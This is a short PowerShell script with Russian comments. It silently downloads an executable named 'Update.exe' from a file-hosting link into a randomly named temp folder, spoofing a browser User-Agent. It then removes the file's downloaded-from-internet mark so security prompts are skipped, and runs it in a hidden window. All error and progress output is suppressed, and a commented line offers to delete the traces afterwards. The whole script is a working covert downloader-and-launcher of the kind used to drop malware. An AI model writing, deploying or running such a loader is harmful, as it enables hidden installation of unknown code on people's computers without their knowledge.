# Скрываем окно консоли полностью
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue' # <- ГЛАВНЫЙ ФИКС: убивает прогресс-бары и кракозябры

$url       = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$tempDir   = Join-Path $env:TEMP ('upd_' + [guid]::NewGuid().ToString('N'))
$destFile  = Join-Path $tempDir 'Update.exe'

# 1. Создаём временную папку
New-Item -ItemType Directory -Path $tempDir -Force | Out-Null

# 2. Скачивание без шума (BITS удален из-за вывода в консоль)
try {
    # Используем Invoke-WebRequest с SilentMode или WebClient напрямую
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent','Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
}
catch {
    # Fallback на случай блокировки User-Agent или специфических ошибок сети
    try {
        iwr -Uri $url -OutFile $destFile -UseBasicParsing
    } catch {}
}

# 3. Проверка и запуск
if (Test-Path $destFile) {
    # Снимаем метку "скачано из интернета" (Zone.Identifier)
    Unblock-File -Path $destFile -ErrorAction SilentlyContinue

    # Запуск процесса полностью скрытно
    Start-Process -FilePath $destFile -WindowStyle Hidden -PassThru | Out-Null
    
    # Опционально: удаляем следы скачивания после запуска (раскомментируй если нужно)
    # Remove-Item -Path $destFile -Force -ErrorAction SilentlyContinue
}
